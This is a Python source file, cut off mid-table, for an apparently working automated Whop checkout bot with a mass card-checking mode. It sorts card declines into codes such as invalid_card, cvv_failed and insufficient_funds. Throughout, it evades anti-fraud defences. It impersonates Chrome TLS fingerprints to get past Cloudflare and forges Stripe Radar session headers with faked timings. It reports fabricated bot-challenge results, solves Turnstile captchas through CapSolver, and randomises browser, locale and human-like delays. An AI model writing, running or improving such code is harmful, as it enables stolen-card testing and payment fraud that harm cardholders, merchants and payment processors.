import base64
import gzip
import hashlib
import json
import os
import random
import re
import secrets
import string
import struct
import sys
import time
import uuid
from contextlib import nullcontext
from datetime import datetime
from datetime import timedelta
from datetime import timezone as dt_timezone
from urllib.parse import quote, urlparse

try:
    from zoneinfo import ZoneInfo  # Windows may need: pip install tzdata
except ImportError:
    pass

# One-shot flag for js_tz_offset() — set True after the first attempt to
# auto-install the `tzdata` PyPI package, so we don't re-run pip on every
# subsequent call if the install itself failed.
_TZDATA_REPAIR_ATTEMPTED = False

import requests
# curl_cffi provides Chrome TLS-fingerprint impersonation (JA3/JA4 + HTTP/2
# settings). Plain `requests` negotiates a Python/OpenSSL fingerprint that
# Cloudflare instantly flags — it serves a 200 challenge page with no checkout
# session data, which surfaces as "could not extract session/secret (HTTP 200)".
# All checkout-facing HTTP goes through cffi_requests; plain requests is kept
# only for third-party utility calls (BIN lookup, Nominatim) where
# fingerprinting doesn't matter.
from curl_cffi import requests as cffi_requests

# Windows consoles often default to cp1252, which can't encode ✓ · → etc.
# Force UTF-8 so rich glyphs never crash the encoder.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding='utf-8')
    except Exception:
        pass

try:
    from rich.align import Align
    from rich.console import Console
    from rich.markup import escape
    from rich.panel import Panel
    from rich.prompt import Confirm, Prompt
    from rich.table import Table
    from rich.text import Text
    from rich.theme import Theme
    from rich import box
except ImportError:
    print('This tool needs the "rich" library.  Install it with:\n\n    pip install rich\n')
    raise SystemExit(1)


# ─────────────────────────────  UI toolkit  ──────────────────────────────
THEME = Theme({
    'accent':  'bold #a78bfa',
    'accent2': '#7c3aed',
    'ok':      'bold #34d399',
    'warn':    'bold #fbbf24',
    'err':     'bold #f87171',
    'muted':   '#8b8b8b',
    'label':   '#b4b4b4',
    'value':   'bold #f5f5f5',
})
console = Console(theme=THEME, highlight=False, legacy_windows=False)
PANEL_W = 66

# Silences all step/spinner chatter during mass-check runs — only the final
# per-card result line should print. Delays (human_pause) still happen, just
# without the visible spinner.
QUIET = False


def banner():
    console.print()
    content = Text(justify='center')
    content.append('WHOP  CHECKOUT\n', style='accent')
    content.append('automated · fingerprint-matched · proxy-aware', style='muted')
    console.print(Panel(content, box=box.DOUBLE, border_style='accent2',
                        padding=(1, 4), width=PANEL_W))


def section(title):
    console.print()
    console.rule(f'[accent]{title}[/]', style='accent2', align='left')


def ask(label, hint=None, default=None):
    prompt_txt = f'[label]{label:<13}[/]'
    if hint:
        prompt_txt += f'[muted]{hint}[/] '
    res = Prompt.ask(prompt_txt, default=default, show_default=False, console=console)
    return (res or '').strip()


def line_ok(label, detail=''):
    if QUIET:
        return
    txt = f'  [ok]✓[/] [value]{label:<11}[/]'
    if detail:
        txt += f' [muted]{escape(str(detail))}[/]'
    console.print(txt)


def line_step(label, code, detail=''):
    if QUIET:
        return
    good = bool(code) and 200 <= code < 300
    style, mark = ('ok', '✓') if good else ('err', '✗')
    txt = f'  [{style}]{mark}[/] [value]{label:<11}[/] [{style}]{code}[/]'
    if detail:
        txt += f'  [muted]{escape(str(detail))}[/]'
    console.print(txt)


OUTCOME_STYLE = {
    'ok':      ('ok', '✓'),
    'action':  ('warn', '⚠'),
    'failed':  ('err', '✗'),
    'pending': ('accent2', '…'),
    'unknown': ('muted', '?'),
}


def line_outcome(label, code, kind, detail=''):
    """Like line_step, but colored by the parsed checkout outcome (ok/action/
    failed/pending) rather than the HTTP status code — whop returns HTTP 200
    even when the purchase itself failed or needs action."""
    if QUIET:
        return
    style, mark = OUTCOME_STYLE.get(kind, OUTCOME_STYLE['unknown'])
    txt = f'  [{style}]{mark}[/] [value]{label:<11}[/] [{style}]{code}[/]'
    if detail:
        txt += f'  [{style}]{escape(str(detail))}[/]'
    console.print(txt)


def line_warn(text):
    if QUIET:
        return
    console.print(f'  [warn]![/] [warn]{escape(str(text))}[/]')


def line_err(text):
    console.print(f'  [err]✗[/] [err]{escape(str(text))}[/]')


def human_pause(low, high, label):
    """Randomized human-cadence delay. Still sleeps in quiet mode — only the
    visible spinner is suppressed — so anti-fraud timing stays intact."""
    delay = random.uniform(low, high)
    with working(f'waiting {delay:.1f}s · {label}'):
        time.sleep(delay)


def working(message):
    """Spinner context manager for an in-flight step. No-op display when QUIET."""
    if QUIET:
        return nullcontext()
    return console.status(f'[accent2]{message}[/]', spinner='dots', spinner_style='accent2')


def mask_proxy(proxies):
    return re.sub(r'//[^@]+@', '//••••@', list(proxies.values())[0])


def whop_messages(data):
    """Pull every human-readable message whop embeds in a checkout response:
    task failures/results, the errors map, and any action-required prompt
    (e.g. 'log in to an existing account'). These carry the real outcome —
    the top-level HTTP status is 200 even when the purchase itself failed."""
    out = []
    seen_text = set()

    def add(text, tag=None):
        if not text or text in seen_text:
            return
        seen_text.add(text)
        out.append(f'{text} [{tag}]' if tag else text)

    for task in (data.get('tasks') or []):
        add(task.get('message'), task.get('status') or task.get('stage'))
    for field_errors in (data.get('errors') or {}).values():
        if isinstance(field_errors, dict):
            for msgs in field_errors.values():
                for m in (msgs if isinstance(msgs, list) else [msgs]):
                    add(m)

    # 2026-11 REST API shapes: errors are flat objects, not the old task list.
    for key in ('last_confirm_error', 'blocking_error', 'last_payment_error'):
        err = data.get(key)
        if isinstance(err, dict):
            msg = (err.get('message') or err.get('decline_code')
                   or err.get('code'))
            add(msg, err.get('code') and key)
        elif isinstance(err, str):
            add(err)
    for field_errors in (data.get('requirements') or []):
        if isinstance(field_errors, dict):
            add(field_errors.get('message'), field_errors.get('code'))

    next_action = data.get('next_action') or {}
    na_type = str((next_action or {}).get('type') or '')
    if na_type and na_type not in ('wait_for_payment', 'complete'):
        add(f'Action required: {na_type}')
    return out


def describe_session(resp):
    """The server's ACTUAL answer, field by field — no paraphrase.

    The bot used to report only our own verdict ('payment=processing'), which
    hides the one thing the operator wants: what Whop/Stripe really returned.
    This renders the raw session state: session status, payment object,
    next_action, every error field and the quote, plus the untouched JSON for
    anything else.
    """
    try:
        data = resp.json()
    except Exception:
        return {'raw': (resp.text or '').strip()[:400]}
    if not isinstance(data, dict):
        return {'raw': str(data)[:400]}
    pay = data.get('payment') or {}
    if not isinstance(pay, dict):
        pay = {}
    na = data.get('next_action') or {}
    if not isinstance(na, dict):
        na = {}
    errs = {}
    for key in ('last_confirm_error', 'blocking_error', 'last_payment_error'):
        val = data.get(key)
        if isinstance(val, dict):
            errs[key] = (val.get('code') or val.get('decline_code')
                         or val.get('message') or val)
        elif isinstance(val, str) and val:
            errs[key] = val
    quote = ((data.get('quote') or {}).get('breakdown') or {}).get('total') or {}
    out = {
        'status': data.get('status'),
        'payment': pay.get('status'),
        'payment_id': pay.get('id'),
        'settling': bool(pay.get('settling')),
        'next_action': na.get('type'),
        'poll_after': na.get('poll_after_seconds'),
        'errors': errs,
        'amount': quote.get('amount'),
        'currency': quote.get('currency'),
    }
    extra = {k: v for k, v in data.items()
             if k not in ('status', 'payment', 'next_action', 'quote',
                          'last_confirm_error', 'blocking_error',
                          'last_payment_error', 'requirements', 'items',
                          'seller', 'branding', 'payment_method_configuration',
                          'payment_method_options', 'checkout_configuration',
                          'available_currencies', 'entry', 'metadata')}
    out['raw'] = json.dumps(extra, separators=(',', ':'), default=str)[:400]
    return out


def format_session(snap):
    """One line with the real server state — this is what the operator reads."""
    if 'raw' in snap and len(snap) == 1:
        return f"raw → {snap['raw'][:300]}"
    bits = []
    if snap.get('status'):
        bits.append(f"status={snap['status']}")
    if snap.get('payment'):
        bits.append(f"payment={snap['payment']}"
                    f"{' (settling)' if snap.get('settling') else ''}"
                    f"{' ' + str(snap['payment_id']) if snap.get('payment_id') else ''}")
    elif snap.get('payment_id'):
        bits.append(f"payment_id={snap['payment_id']}")
    if snap.get('next_action'):
        bits.append(f"next_action={snap['next_action']}")
        if snap.get('poll_after'):
            bits.append(f"poll_after={snap['poll_after']}")
    if snap.get('errors'):
        bits.append('errors=' + '; '.join(
            f'{k}:{v}' for k, v in snap['errors'].items()))
    else:
        bits.append('errors=none')
    if snap.get('amount') is not None:
        bits.append(f"amount={snap.get('amount')} {snap.get('currency') or ''}".rstrip())
    return ' · '.join(bits)


def response_brief(resp):
    """Short human-readable outcome from a whop checkout API response."""
    try:
        data = resp.json()
    except Exception:
        return (resp.text or '').strip()[:200]
    if not isinstance(data, dict):
        return str(data)[:200]

    msgs = whop_messages(data)
    if msgs:
        return ' · '.join(msgs)

    bits = []
    if data.get('status') is not None:
        bits.append(f"status={data['status']}")
    pay = data.get('payment') or {}
    if isinstance(pay, dict) and pay.get('status'):
        bits.append(f"payment={pay['status']}")
        if pay.get('settling'):
            bits.append('settling')
    if data.get('completed') is not None:
        bits.append(f"completed={data['completed']}")
    if data.get('tasks'):
        bits.append(f"tasks={len(data['tasks'])}")
    if not bits:
        # Bare error payloads (e.g. 422 {"email": "..."}) carry their message
        # as a plain string value — surface it instead of a useless "ok".
        for k, v in list(data.items())[:8]:
            if isinstance(v, str) and v:
                bits.append(f'{k}: {v}')
            elif (isinstance(v, list) and v
                  and all(isinstance(x, str) for x in v)):
                bits.append(f'{k}: {", ".join(v)}')
    return ' · '.join(bits) or 'ok'


# payment.status values that mean the money moved. `requires_capture` is an
# auth hold that Whop captures itself, so it counts as a charge.
_CHARGED_STATUSES = ('succeeded', 'requires_capture')
_DEAD_STATUSES = ('failed', 'canceled', 'cancelled', 'expired',
                  'requires_payment_method', 'requires_source',
                  'requires_source_action')
# `requires_confirmation` is NOT dead on its own: the payment element only gives
# up when it comes with `last_payment_error`, otherwise it keeps waiting for the
# challenge. Used for the classifier below.
_PAY_ACTIONS = ('requires_action', 'requires_confirmation')
# `processing` is NOT terminal: the raw provider status (the payment element's
# own poller, complete-payment-flow §x()) only settles it once
# `processing_details` is null, and Whop's own `payment.settling` flag means the
# capture is still in flight. Treating a bare `processing` as a charge (or as a
# terminal `completed` session) is what made every run report a false "ok".
# next_action types that need an out-of-band step before the money moves.
_ACTION_TYPES = ('complete', 'authenticate', 'upgrade_authentication',
                 'redirect', 'display_instructions', 'await_claim',
                 'verify_phone', 'login_required')


# Whop's own failure wording → a stable code the batch runner can act on.
# The API exposes nothing deeper (no decline_code on `last_confirm_error`), so
# the message is the only signal — but it does distinguish a dead PAN from a
# bad CVV from a risk block.
_PAY_FAIL_CODES = (
    ('card number is incorrect', 'invalid_card'),
    ('incorrect card number', 'invalid_card'),
    ('security code', 'cvv_failed'),
    ('cvc', 'cvv_failed'),
    ('expiration date', 'card_expired'),
    ('expired card', 'card_expired'),
    ('security reasons', 'risk_block'),
    ('insufficient funds', 'insufficient_funds'),
    ('do not honor', 'do_not_honor'),
    ('could not be processed', 'declined_generic'),
    ('3d secure', '3ds_failed'),
    ('authentication', '3ds_failed'),
)


def classify_payment_failure(text):
    """Stable code for Whop's failure wording (falls back to payment_failed)."""
    low = (text or '').lower()
    for needle, code in _PAY_FAIL_CODES:
        if needle in low:
            return code
    return 'payment_failed'


def checkout_outcome(resp):
    """Classify the real result of a checkout session call. HTTP 200 only means
    the request was accepted — whop reports the business-logic result (declined,
    blocked, 3DS, OTP) inside the JSON body, not in the status code. Returns
    ('ok' | 'action' | 'failed' | 'pending' | 'unknown', detail)."""
    if not (200 <= resp.status_code < 300):
        return 'failed', response_brief(resp)
    try:
        data = resp.json()
    except Exception:
        return 'unknown', (resp.text or '').strip()[:200]
    if not isinstance(data, dict):
        return 'unknown', str(data)[:200]

    detail = ' · '.join(whop_messages(data)) or response_brief(resp)

    status = str(data.get('status') or '').lower()
    pay = data.get('payment') or {}
    if not isinstance(pay, dict):
        pay = {}
    pay_status = str(pay.get('status') or '').lower()
    na_type = str(((data.get('next_action') or {}) or {}).get('type') or '').lower()

    # A hard block or a rejected confirm is terminal regardless of status.
    if data.get('blocking_error') or data.get('last_confirm_error'):
        # Prefix the stable code so the caller can triage without matching on
        # Whop's prose ("could not be processed" vs "card number is incorrect").
        err = data.get('last_confirm_error') or data.get('blocking_error')
        msg = err.get('message') if isinstance(err, dict) else str(err or '')
        code = classify_payment_failure(msg)
        return 'failed', f'{code} · {detail}' if detail != code else code
    last_pay_err = data.get('last_payment_error')
    # The payment is the money: it outranks every session-level status.
    if pay_status in _CHARGED_STATUSES:
        return 'ok', detail
    if pay_status in _DEAD_STATUSES:
        return 'failed', detail
    if pay_status in _PAY_ACTIONS:
        # Needs a challenge step. Only `last_payment_error` makes it a decline
        # (that is exactly the client's own terminal test).
        if isinstance(last_pay_err, dict) and (
                last_pay_err.get('code') or last_pay_err.get('decline_code')
                or last_pay_err.get('message')):
            return 'failed', detail
        if na_type in _ACTION_TYPES or pay_status == 'requires_action':
            return 'action', detail
        return 'pending', detail
    if pay_status == 'processing':
        # Settling is internal and asynchronous — keep polling instead of
        # calling it a charge, and never let `status=completed` short-circuit it.
        settle = ' · settling' if pay.get('settling') else ''
        return 'pending', f'payment=processing{settle}'
    if na_type in _ACTION_TYPES:
        return 'action', detail
    # A completed session with no payment object at all (waitlist / free claim)
    # is terminal-success; with a payment we already handled it above.
    if status == 'completed' and not pay_status:
        return 'ok', detail
    if status in _DEAD_STATUSES:
        return 'failed', detail
    # `wait_for_payment` / `processing` session states mean the processor is
    # still working — poll again.
    return 'pending', detail


BT_API_KEY = 'key_prod_us_pub_3gzPRk4Fuomp1aXof2qYWw'

# API version the deployed checkout SPA pins (captured from its own requests).
# Anything older is still accepted, but the private-schema shape only exists
# on the current version — and the payment path differs between them.
API_VERSION_DATE = '2026-11-14'

# Sentry release of the deployed checkout bundle. It is echoed in every
# `baggage` header and is also the `collector.build` in `browser_behavior_v1`,
# so the two must agree with the live build. Verified live 2026-11-17 by
# _harvest_signals.py; re-harvest when Whop ships a new deploy (a stale build in
# ``baggage`` is a build-mismatch tell for the edge).
_WHOP_BUILD = 'cb94f455e71d50c54dbd8217b4795d636804eb9f'

# curl_cffi defaults to NO timeout, so one stalled socket pins a worker thread
# for the rest of the run. Page/state reads get 20s; submit/PATCH calls get 30s
# so a slow processor response isn't cut off mid-charge.
_HTTP_TIMEOUT = 20
_SUBMIT_TIMEOUT = 30

# The checkout API (Whop's 2026-11 REST cut-over). The old TSR route
# (`POST /checkout/api`, `/checkout/<id>/api/`) now answers document requests
# only — hitting it with `accept: application/json` returns 406 "Only HTML
# requests are supported here". Sessions are created at
# `POST /checkout_sessions` and driven at `/checkout_sessions/{id}`, with the
# session's `client_secret` passed as a query param.
API_BASE = 'https://whop.com/api/v1'
API_SESSIONS = f'{API_BASE}/checkout_sessions'
API_CONFIRMATION_TOKENS = f'{API_BASE}/confirmation_tokens'
API_PAYMENTS = f'{API_BASE}/payments'

# ── Bot challenge (Whop-Challenge / Whop-Challenge-Passive) ───────────────
# The checkout client mounts a passive bot check and reports its status on the
# `confirmation_tokens` POST as `<state> <challenge-jwt> <outcome>`. The status
# is `unsolved - not_started` before a token exists and `unsolved <jwt>
# failed budget-<code>` once a mounted challenge blew its 20s render budget
# (`budget` + Turnstile's 600010 timeout). Every real request chain carries one
# at that point; leaving it off is a "client that ignores the challenge
# system" tell.
_challenge = {'passive': None, 'active': None}
# How long the passive widget is allowed to render before it is reported as a
# budget failure. The real one gave up at ~8.4s.
_PASSIVE_BUDGET = (7.0, 10.0)
# Active challenges are Turnstile-invisible widgets rendered in an iframe, so a
# token needs a browser. With a CapSolver key configured we mint one out of
# band; without one a `challenge_required` stays a clean, retryable verdict.
_CAPSOLVER_KEY = os.environ.get('WP_CAPSOLVER_KEY', '').strip()
_CHALLENGE_BUDGET = 45.0


def passive_header():
    """Headers carrying the current passive-challenge status (+ any active
    challenge proof minted earlier in this run)."""
    headers = {}
    if _challenge['passive']:
        headers['Whop-Challenge-Passive'] = _challenge['passive']
    if _challenge['active']:
        headers['Whop-Challenge'] = _challenge['active']
    return headers


def prime_challenge(session, account_id, _emit):
    """Request a passive challenge before the confirmation token.

    A real checkout creates one on page load (`POST /confirmation_tokens/
    challenge` → `{challenge_token, url}`), mounts the Turnstile widget in a
    hidden iframe and, when the widget can't finish inside its budget, retries
    the call reporting exactly that failure. We have no JS engine, so the
    honest form of the same story is to wait out the budget and report
    `failed budget-600010` — which is what the real run produced here too.
    Best-effort: any failure leaves the previous value in place.
    """
    try:
        resp = session.post(
            f'{API_CONFIRMATION_TOKENS}/challenge',
            headers={'accept': 'application/json', 'content-type': 'application/json',
                     'origin': 'https://whop.com', 'referer': 'https://whop.com/',
                     **passive_header()},
            json={'account_id': account_id}, timeout=_HTTP_TIMEOUT,
        )
        if resp.status_code >= 300:
            return
        token = (resp.json() or {}).get('challenge_token')
    except Exception:
        return
    if not token:
        return
    budget = random.uniform(*_PASSIVE_BUDGET)
    _emit(f"Passive challenge mounted (budget {budget:.1f}s, no JS solver)")
    time.sleep(budget)
    _challenge['passive'] = f'unsolved {token} failed budget-600010'
    _emit("Passive challenge → budget failure reported")


def _create_radar_session(session, _emit):
    """Open a Stripe Radar session and return the headers Stripe expects.

    The real card checkout loads Stripe.js, which posts `radar/session` and then
    sends `x-stripe-radar-session` + `x-stripe-radar-collection` on the
    confirmation token. Whop's card path is Stripe-backed, so a payment method
    created with no radar session is a fingerprint gap. Best-effort: on any
    failure the headers are simply omitted.
    """
    try:
        muid = session.cookies.get('__stripe_mid') or secrets.token_hex(21)
        sid = session.cookies.get('__stripe_sid') or secrets.token_hex(21)
        # Keep the jar consistent with whatever we minted: the beacon and this
        # session must carry the same ids for Stripe to link them.
        for name, value in (('__stripe_mid', muid), ('__stripe_sid', sid)):
            if not session.cookies.get(name):
                session.cookies.set(name, value, domain='.whop.com', path='/')
        started = time.monotonic()
        resp = session.post(
            'https://api.stripe.com/v1/radar/session',
            data={
                'guid': secrets.token_hex(21),
                'muid': muid,
                'sid': sid,
                'referrer': 'https://whop.com',
                'payment_user_agent': _STRIPE_JS_AGENT,
                'key': STRIPE_PK,
                '_stripe_version': _STRIPE_API_VERSION,
            },
            headers={'content-type': 'application/x-www-form-urlencoded',
                     'origin': 'https://js.stripe.com',
                     'referer': 'https://js.stripe.com/'},
            timeout=_HTTP_TIMEOUT,
        )
        if resp.status_code >= 300:
            return {}
        rse = (resp.json() or {}).get('id')
    except Exception:
        return {}
    if not rse:
        return {}
    _emit("Stripe Radar session linked")
    return {
        'x-stripe-radar-session': rse,
        # The collector reports its own elapsed time; the real one runs ~10s
        # (it is attached at page load, not at tokenize), so a sub-second
        # value here says the run started moments ago.
        'x-stripe-radar-collection': json.dumps(
            {'version': 1, 'status': 'ready',
             'elapsed_ms': random.randint(8000, 13000)},
            separators=(',', ':')),
    }


def _decode_jwt_payload(token):
    """Payload of a challenge JWT (unverified) — the client does the same to
    read `page` + `challenges[]` before rendering the widget."""
    try:
        part = token.split('.')[1]
        part += '=' * (-len(part) % 4)
        return json.loads(base64.urlsafe_b64decode(part))
    except Exception:
        return {}


def challenge_required(resp):
    """Parsed `challenge_required` error, or None.
      {'type': ..., 'message': ..., 'token': ..., 'url': ...}"""
    try:
        data = resp.json()
    except Exception:
        data = None
    if not isinstance(data, dict):
        return None
    err = data.get('error')
    if not isinstance(err, dict) or err.get('type') != 'challenge_required':
        return None
    return err


def _capsolver_turnstile(site_key, page_url, action, cdata):
    """Mint a Turnstile token through CapSolver. Returns the token or None."""
    if not _CAPSOLVER_KEY:
        return None
    task = {
        'type': 'AntiTurnstileTaskProxyLess',
        'websiteURL': page_url,
        'websiteKey': site_key,
        'metadata': {k: v for k, v in (('action', action), ('cdata', cdata)) if v},
    }
    try:
        r = requests.post('https://api.capsolver.com/createTask',
                          json={'clientKey': _CAPSOLVER_KEY, 'task': task},
                          timeout=_HTTP_TIMEOUT)
        task_id = (r.json() or {}).get('taskId')
        if not task_id:
            return None
        deadline = time.monotonic() + _CHALLENGE_BUDGET
        while time.monotonic() < deadline:
            time.sleep(2)
            rr = requests.post('https://api.capsolver.com/getTaskResult',
                               json={'clientKey': _CAPSOLVER_KEY, 'taskId': task_id},
                               timeout=_HTTP_TIMEOUT)
            body = rr.json() or {}
            if body.get('status') == 'ready':
                sol = body.get('solution') or {}
                return sol.get('token') or sol.get('gRecaptchaResponse')
            if body.get('status') == 'failed':
                return None
            if body.get('errorId'):
                return None
    except Exception:
        return None
    return None


def solve_challenge(session, error, _emit):
    """Answer an active bot challenge and pin the resulting proof header.
    Returns True when a proof was minted (the caller may retry once)."""
    token = error.get('challenge_token') or error.get('token')
    if not token:
        return False
    payload = _decode_jwt_payload(token)
    challenges = [c for c in (payload.get('challenges') or []) if isinstance(c, dict)]
    page_url = payload.get('page') or ''
    provider = ''
    for chal in challenges:
        provider = chal.get('provider') or ''
        if str(chal.get('vendor') or '').lower() != 'turnstile':
            continue
        params = chal.get('params') or {}
        solved = _capsolver_turnstile(
            chal.get('site_key') or '', page_url,
            params.get('action'), params.get('cdata'))
        if solved:
            # Format read straight out of the client: `${provider} ${token} ${proof}`.
            _challenge['active'] = f'{provider} {token} {solved}'
            _challenge['passive'] = f'unsolved {token} solved'
            _emit(f"Bot challenge solved ({provider}) — retrying")
            return True
    _emit("Bot challenge required — no solver configured (challenge_required)")
    return False


def post_with_challenge(session, url, *, headers, emit=None, **kwargs):
    """POST that transparently answers a `challenge_required` once."""
    resp = session.post(url, headers=headers, **kwargs)
    if emit is None:
        return resp
    if challenge_required(resp) and solve_challenge(session, challenge_required(resp), emit):
        headers = {**headers, **passive_header()}
        resp = session.post(url, headers=headers, **kwargs)
    return resp


def _poll_delay(data, fallback=3.0):
    """Poll cadence from `next_action.poll_after_seconds` — the client clamps it
    to 1-60s and defaults to 3s. Ignoring it made us poll ~5x faster than the
    real checkout page, which is a visible timing anomaly (and pure extra
    requests)."""
    na = data.get('next_action') if isinstance(data, dict) else None
    val = (na or {}).get('poll_after_seconds')
    if not isinstance(val, (int, float)) or isinstance(val, bool):
        return fallback
    return min(60.0, max(1.0, float(val)))

# 2fa inbox poll cadence. This polls the emailnator inbox, not Whop, so the
# interval carries no fingerprint signal — the old fixed 4s was pure latency.
# Env-tunable (WP_2FA_INTERVAL), clamped to 0.5-5.0s.
try:
    _2FA_INTERVAL = min(5.0, max(0.5, float(os.environ.get('WP_2FA_INTERVAL', '1.5'))))
except ValueError:
    _2FA_INTERVAL = 1.5

# How long to keep polling once the session is `completed` and the payment is
# merely `processing`. This is the only window where extra waiting can still
# turn into a `succeeded`, and a real settle lands in 2-10s; 25s covers a slow
# processor without stalling the run (a QA seller whose payments never settle
# would otherwise cost the full budget on every card). Env-tunable
# (WP_SETTLE_GRACE), clamped 10-600s.
try:
    _SETTLE_GRACE = min(600.0, max(10.0, float(os.environ.get('WP_SETTLE_GRACE', '25'))))
except ValueError:
    _SETTLE_GRACE = 25.0

# Chrome version — kept reasonably current. Fraud systems flag outdated
# browser versions as suspicious. Updated periodically.
CHROME_MAJOR = '157'
CHROME_FULL = f'{CHROME_MAJOR}.0.8103.78'
CHROME_UA = (
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
    'AppleWebKit/537.36 (KHTML, like Gecko) '
    f'Chrome/{CHROME_MAJOR}.0.0.0 Safari/537.36'
)
# The GREASE brand is `Not-A.Brand/99` from Chrome 135 on (it was `Not)A;Brand/24`
# before) and the greased brand occupies the FIRST slot — that ordering is what
# Chrome 157 actually sends, and the device collector reports the same list in
# `ua_full_version`.
SEC_CH_UA = (
    '"Not-A.Brand";v="99", '
    f'"Google Chrome";v="{CHROME_MAJOR}", '
    f'"Chromium";v="{CHROME_MAJOR}"'
)
SEC_CH_UA_PLATFORM = '"Windows"'

# Mobile (Android Chrome) profile — sampled alongside the desktop profile so
# each run looks like either a laptop or a phone customer.
MOBILE_UA = (
    'Mozilla/5.0 (Linux; Android 10; K) '
    'AppleWebKit/537.36 (KHTML, like Gecko) '
    f'Chrome/{CHROME_MAJOR}.0.0.0 Mobile Safari/537.36'
)
MOBILE_SEC_CH_UA_PLATFORM = '"Android"'

# minutes east of UTC. browser_time_difference in the whop payload uses JS
# getTimezoneOffset() convention (minutes WEST of UTC) so we negate on use.
COUNTRY_DEFAULTS = {
    'US': {'timezone': 'America/New_York',    'tz_east_min': -300, 'language': 'en-US'},
    'CA': {'timezone': 'America/Toronto',     'tz_east_min': -300, 'language': 'en-CA'},
    'MX': {'timezone': 'America/Mexico_City', 'tz_east_min': -360, 'language': 'es-MX'},
    'BR': {'timezone': 'America/Sao_Paulo',   'tz_east_min': -180, 'language': 'pt-BR'},
    'AR': {'timezone': 'America/Argentina/Buenos_Aires', 'tz_east_min': -180, 'language': 'es-AR'},
    'CL': {'timezone': 'America/Santiago',    'tz_east_min': -240, 'language': 'es-CL'},
    'CO': {'timezone': 'America/Bogota',      'tz_east_min': -300, 'language': 'es-CO'},
    'GB': {'timezone': 'Europe/London',       'tz_east_min':    0, 'language': 'en-GB'},
    'IE': {'timezone': 'Europe/Dublin',       'tz_east_min':    0, 'language': 'en-IE'},
    'DE': {'timezone': 'Europe/Berlin',       'tz_east_min':   60, 'language': 'de-DE'},
    'FR': {'timezone': 'Europe/Paris',        'tz_east_min':   60, 'language': 'fr-FR'},
    'ES': {'timezone': 'Europe/Madrid',       'tz_east_min':   60, 'language': 'es-ES'},
    'IT': {'timezone': 'Europe/Rome',         'tz_east_min':   60, 'language': 'it-IT'},
    'NL': {'timezone': 'Europe/Amsterdam',    'tz_east_min':   60, 'language': 'nl-NL'},
    'CH': {'timezone': 'Europe/Zurich',       'tz_east_min':   60, 'language': 'de-CH'},
    'SE': {'timezone': 'Europe/Stockholm',    'tz_east_min':   60, 'language': 'sv-SE'},
    'NO': {'timezone': 'Europe/Oslo',         'tz_east_min':   60, 'language': 'nb-NO'},
    'DK': {'timezone': 'Europe/Copenhagen',   'tz_east_min':   60, 'language': 'da-DK'},
    'FI': {'timezone': 'Europe/Helsinki',     'tz_east_min':  120, 'language': 'fi-FI'},
    'PL': {'timezone': 'Europe/Warsaw',       'tz_east_min':   60, 'language': 'pl-PL'},
    'TR': {'timezone': 'Europe/Istanbul',     'tz_east_min':  180, 'language': 'tr-TR'},
    'RU': {'timezone': 'Europe/Moscow',       'tz_east_min':  180, 'language': 'ru-RU'},
    'AE': {'timezone': 'Asia/Dubai',          'tz_east_min':  240, 'language': 'ar-AE'},
    'SA': {'timezone': 'Asia/Riyadh',         'tz_east_min':  180, 'language': 'ar-SA'},
    'IL': {'timezone': 'Asia/Jerusalem',      'tz_east_min':  120, 'language': 'he-IL'},
    'IN': {'timezone': 'Asia/Calcutta',       'tz_east_min':  330, 'language': 'en-IN'},
    'PK': {'timezone': 'Asia/Karachi',        'tz_east_min':  300, 'language': 'en-PK'},
    'BD': {'timezone': 'Asia/Dhaka',          'tz_east_min':  360, 'language': 'bn-BD'},
    'CN': {'timezone': 'Asia/Shanghai',       'tz_east_min':  480, 'language': 'zh-CN'},
    'HK': {'timezone': 'Asia/Hong_Kong',      'tz_east_min':  480, 'language': 'zh-HK'},
    'TW': {'timezone': 'Asia/Taipei',         'tz_east_min':  480, 'language': 'zh-TW'},
    'JP': {'timezone': 'Asia/Tokyo',          'tz_east_min':  540, 'language': 'ja-JP'},
    'KR': {'timezone': 'Asia/Seoul',          'tz_east_min':  540, 'language': 'ko-KR'},
    'SG': {'timezone': 'Asia/Singapore',      'tz_east_min':  480, 'language': 'en-SG'},
    'MY': {'timezone': 'Asia/Kuala_Lumpur',   'tz_east_min':  480, 'language': 'en-MY'},
    'TH': {'timezone': 'Asia/Bangkok',        'tz_east_min':  420, 'language': 'th-TH'},
    'ID': {'timezone': 'Asia/Jakarta',        'tz_east_min':  420, 'language': 'id-ID'},
    'PH': {'timezone': 'Asia/Manila',         'tz_east_min':  480, 'language': 'en-PH'},
    'VN': {'timezone': 'Asia/Ho_Chi_Minh',    'tz_east_min':  420, 'language': 'vi-VN'},
    'AU': {'timezone': 'Australia/Sydney',    'tz_east_min':  600, 'language': 'en-AU'},
    'NZ': {'timezone': 'Pacific/Auckland',    'tz_east_min':  720, 'language': 'en-NZ'},
    'ZA': {'timezone': 'Africa/Johannesburg', 'tz_east_min':  120, 'language': 'en-ZA'},
    'NG': {'timezone': 'Africa/Lagos',        'tz_east_min':   60, 'language': 'en-NG'},
    'KE': {'timezone': 'Africa/Nairobi',      'tz_east_min':  180, 'language': 'en-KE'},
    'EG': {'timezone': 'Africa/Cairo',        'tz_east_min':  120, 'language': 'ar-EG'},
    'MA': {'timezone': 'Africa/Casablanca',   'tz_east_min':   60, 'language': 'ar-MA'},
    # ── Countries added to match expanded ADDRESS_POOL / NAME_POOLS ──
    'PT': {'timezone': 'Europe/Lisbon',       'tz_east_min':    0, 'language': 'pt-PT'},
    'AT': {'timezone': 'Europe/Vienna',       'tz_east_min':   60, 'language': 'de-AT'},
    'BE': {'timezone': 'Europe/Brussels',     'tz_east_min':   60, 'language': 'nl-BE'},
    'CZ': {'timezone': 'Europe/Prague',       'tz_east_min':   60, 'language': 'cs-CZ'},
    'GR': {'timezone': 'Europe/Athens',       'tz_east_min':  120, 'language': 'el-GR'},
    'HU': {'timezone': 'Europe/Budapest',     'tz_east_min':   60, 'language': 'hu-HU'},
    'RO': {'timezone': 'Europe/Bucharest',   'tz_east_min':  120, 'language': 'ro-RO'},
    'AR': {'timezone': 'America/Argentina/Buenos_Aires', 'tz_east_min': -180, 'language': 'es-AR'},
    'CL': {'timezone': 'America/Santiago',    'tz_east_min': -240, 'language': 'es-CL'},
    'CO': {'timezone': 'America/Bogota',      'tz_east_min': -300, 'language': 'es-CO'},
    'PE': {'timezone': 'America/Lima',        'tz_east_min': -300, 'language': 'es-PE'},
    'TH': {'timezone': 'Asia/Bangkok',        'tz_east_min':  420, 'language': 'th-TH'},
    'VN': {'timezone': 'Asia/Ho_Chi_Minh',    'tz_east_min':  420, 'language': 'vi-VN'},
